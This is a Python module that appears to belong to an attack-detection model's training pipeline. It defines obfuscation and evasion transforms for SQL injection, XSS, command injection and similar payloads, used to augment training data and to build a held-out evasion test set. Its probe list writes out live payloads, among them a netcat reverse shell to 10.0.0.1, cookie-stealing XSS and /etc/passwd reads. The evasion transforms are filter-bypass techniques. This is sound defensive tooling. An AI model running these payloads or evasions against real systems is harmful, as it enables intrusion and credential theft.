"""Obfuscation transforms of attack payloads: the training list and the evasion list.

Spec 10.2: augment applies encoding and obfuscation variants to training
attacks. Spec 10.4: the test set has an evasion subset of attacks
transformed by obfuscations that are NOT in the training list, so it
measures whether the model generalises to an obfuscation it never saw.

- TRAINING: the obfuscations of spec 10.2 that reach the model. Applied
  only to the train split.
- EVASION: a first, small held-out list of structurally different
  obfuscations. Applied only to test attacks, to build the evasion subset;
  never to train or validation.

URL and double URL encoding (spec 10.2) are not variants: the normaliser
decodes one to three rounds of percent-encoding in every location (C5,
"Decoding"), so the model never sees them; it sees the plain payload.
`normaliser_undoes_url_encoding` states this and a test asserts it on the
probes, so the variants come back if C5 ever stops undoing them. What does
reach the model is a fourth round: the normaliser stops after three,
leaves one visible `%XX` and sets `partial_parse` (C5 G4), and that is the
`over_encoded` training transform.

The two lists are kept apart by `check_lists`, which augment runs before it
writes anything: no name and no family in both, and on a fixed set of
probe payloads no evasion output, decoded as the normaliser decodes a
query value, equals the payload or any training output. That last part
catches only exact equality of outputs: it does not prove that an evasion
transform is semantically new, which is what the family names and their
review are for. Adding a transform to either list means giving it a family
of its own.

Every transform is a function of the payload bytes and a seeded
`random.Random`, so a variant depends only on the seed, the record and the
transform. A transform returns its input unchanged when it does not apply
(no letters to change case, no spaces to replace); augment counts those
as no-ops and writes nothing for them.
"""

import random
import re
import string

import shrike_core

_PUNCT = frozenset(string.punctuation.encode())
_UNRESERVED = frozenset((string.ascii_letters + string.digits + "-._~").encode())


class Transform:
    def __init__(self, name, family, fn, labels=None, doc=""):
        self.name, self.family, self.fn, self.labels, self.doc = name, family, fn, labels, doc

    def applies(self, label):
        return self.labels is None or label in self.labels

    def __call__(self, payload, rng):
        return self.fn(payload, rng)

    def describe(self):
        return {"family": self.family, "labels": sorted(self.labels) if self.labels else "all", "does": self.doc}


def percent_encode(p, rounds, only=None):
    """p percent-encoded `rounds` times; the first round encodes the bytes of `only`, or every byte but -._~ and alphanumerics."""
    for i in range(rounds):
        if i == 0 and only is not None:
            p = b"".join(b"%%%02X" % b if b in only else bytes([b]) for b in p)
        else:
            p = b"".join(bytes([b]) if b in _UNRESERVED else b"%%%02X" % b for b in p)
    return p


def normaliser_undoes_url_encoding(p):
    """Whether one, two and three rounds of URL encoding of p all decode to what p decodes to (C5)."""
    plain = shrike_core.decode("query", p)
    return all(shrike_core.decode("query", percent_encode(p, n)) == plain for n in (1, 2, 3))


def _over_encoded(p, _rng):
    return percent_encode(p, 4, only=_PUNCT)


def _case(p, rng):
    return bytes(b ^ 0x20 if (0x41 <= b <= 0x5A or 0x61 <= b <= 0x7A) and rng.random() < 0.5 else b for b in p)


def _sql_comments(p, _rng):
    return re.sub(rb" +", b"/**/", p)


_SPACES = (b"\t", b"\n", b"\r\n", b"  ")


def _whitespace(p, rng):
    return b"".join(rng.choice(_SPACES) if b == 0x20 else bytes([b]) for b in p)


def _unicode_escape(p, _rng):
    return b"".join(b"\\u%04x" % b if b in _PUNCT else bytes([b]) for b in p)


_SQL_KEYWORDS = re.compile(
    rb"\b(select|union|from|where|and|or|not|order|group|by|having|limit|insert|update|delete|into|values|"
    rb"sleep|benchmark|waitfor|delay|exec|null|concat|char|substring|if|case|when|then|else|end)\b",
    re.IGNORECASE,
)


def _sql_versioned_comments(p, _rng):
    # MySQL executes the content of /*!50000 ... */ on servers from 5.0.0 on.
    return _SQL_KEYWORDS.sub(lambda m: b"/*!50000" + m.group(1) + b"*/", p)


def _html_entities(p, _rng):
    return b"".join(b"&#%d;" % b if b in _PUNCT else bytes([b]) for b in p)


def _overlong_utf8(p, _rng):
    # The two-byte overlong form of an ASCII byte: C0 or C1, then 80 to BF.
    return b"".join(bytes([0xC0 | (b >> 6), 0x80 | (b & 0x3F)]) if b in _PUNCT else bytes([b]) for b in p)


def _fullwidth(p, _rng):
    return b"".join(chr(b + 0xFEE0).encode() if 0x21 <= b <= 0x7E else bytes([b]) for b in p)


# A command injection follows the value an application expects (`alice;id`, `8080|cat …`), where the payload lists
# start at the separator (issue #226). Only a payload that starts with a separator, a substitution, a quote or a line
# break keeps its meaning after a value; others are a no-op.
_CONTEXT_START = re.compile(rb"^(?:[;|&`$'\"\n\r)]|%0[aAdD])")
_CONTEXT_WORDS = ("report", "budget", "notes", "invoice", "draft", "summary", "meeting", "archive", "music", "backup",
                  "plan", "design", "contract", "travel", "garden", "recipe", "family", "team", "shared", "public",
                  "alice", "bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan", "judy")


def ordinary_value(rng):
    """A value an application expects in a parameter: a word, a number, a documentation address or a `.test` host."""
    kind = rng.randrange(5)
    if kind == 0:
        return rng.choice(_CONTEXT_WORDS).encode()
    if kind == 1:
        return str(rng.randrange(0, 10 ** rng.randrange(1, 7))).encode()
    if kind == 2:
        return f"{rng.choice(('192.0.2', '198.51.100', '203.0.113'))}.{rng.randrange(1, 255)}".encode()  # RFC 5737
    if kind == 3:
        return f"{rng.choice(_CONTEXT_WORDS)}.{rng.choice(('lab', 'shop', 'mail', 'files'))}.test".encode()
    return f"{rng.choice(_CONTEXT_WORDS)}{rng.choice(('_', '-', ''))}{rng.randrange(1, 100)}".encode()


def _context_prefix(p, rng):
    return ordinary_value(rng) + p if _CONTEXT_START.match(p) else p


TRAINING = (
    Transform("over_encoded", "percent-encoding", _over_encoded,
              doc="ASCII punctuation percent-encoded four times; the normaliser decodes three (C5 G4)"),
    Transform("case", "case", _case, doc="each ASCII letter's case flipped with probability 1/2"),
    Transform("sql_comments", "sql-inline-comment", _sql_comments, labels={"sqli"}, doc="each run of spaces becomes /**/"),
    Transform("whitespace", "ascii-whitespace", _whitespace, doc="each space becomes a tab, LF, CRLF or two spaces"),
    Transform("unicode_escape", "backslash-u-escape", _unicode_escape, doc="each ASCII punctuation byte as \\u00XX"),
    Transform("context_prefix", "benign-value-prefix", _context_prefix, labels={"cmdi"},
              doc="an ordinary value (word, number, documentation address, .test host) before a payload that starts "
                  "with a separator, substitution, quote or line break"),
)

EVASION = (
    Transform("sql_versioned_comments", "sql-versioned-comment", _sql_versioned_comments, labels={"sqli"},
              doc="each SQL keyword wrapped in a MySQL versioned comment /*!50000...*/"),
    Transform("html_entities", "html-decimal-entity", _html_entities, doc="each ASCII punctuation byte as &#NN; (decimal)"),
    Transform("overlong_utf8", "overlong-utf8", _overlong_utf8, doc="each ASCII punctuation byte as its two-byte overlong UTF-8 form"),
    Transform("fullwidth", "fullwidth-form", _fullwidth, doc="each printable ASCII byte as its fullwidth form U+FF01 to U+FF5E"),
)

# (label, payload) the disjointness check runs on: every class, with
# spaces, punctuation, letters and SQL keywords, so every evasion transform
# changes every probe it applies to.
PROBES = (
    ("sqli", b"' OR 1=1-- "),
    ("sqli", b"1 UNION SELECT username, password FROM users"),
    ("sqli", b"1' and sleep(5)#"),
    ("xss", b"<script>alert(document.cookie)</script>"),
    ("xss", b"<img src=x onerror=alert(1)>"),
    ("cmdi", b"; cat /etc/passwd"),
    ("cmdi", b"| nc -e /bin/sh 10.0.0.1 4444"),
    ("traversal", b"../../../../etc/passwd"),
    ("ssti", b"{{7*7}} ${user.name}"),
    ("xxe", b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>'),
)
PROBE_SEEDS = range(8)


def check_lists(training=TRAINING, evasion=EVASION):
    """Errors if the training and evasion lists overlap; empty when they are disjoint.

    Names, families, and exact equality of decoded outputs on PROBES (see
    the module docstring for what this does not prove).
    """
    errors = []
    names = [t.name for t in training + evasion]
    if len(names) != len(set(names)):
        errors.append(f"transform names repeat: {sorted(n for n in set(names) if names.count(n) > 1)}")
    shared = {t.family for t in training} & {t.family for t in evasion}
    if shared:
        errors.append(f"families in both the training and the evasion list: {sorted(shared)}")
    for label, p in PROBES:
        seen = {shrike_core.decode("query", p)}
        for t in training:
            if t.applies(label):
                for s in PROBE_SEEDS:
                    seen.add(shrike_core.decode("query", t(p, random.Random(s))))
        for t in evasion:
            if not t.applies(label):
                continue
            for s in PROBE_SEEDS:
                out = shrike_core.decode("query", t(p, random.Random(s)))
                if out in seen:
                    errors.append(f"evasion transform {t.name} gives what the payload or a training transform gives for {p!r}")
                    break
    return errors
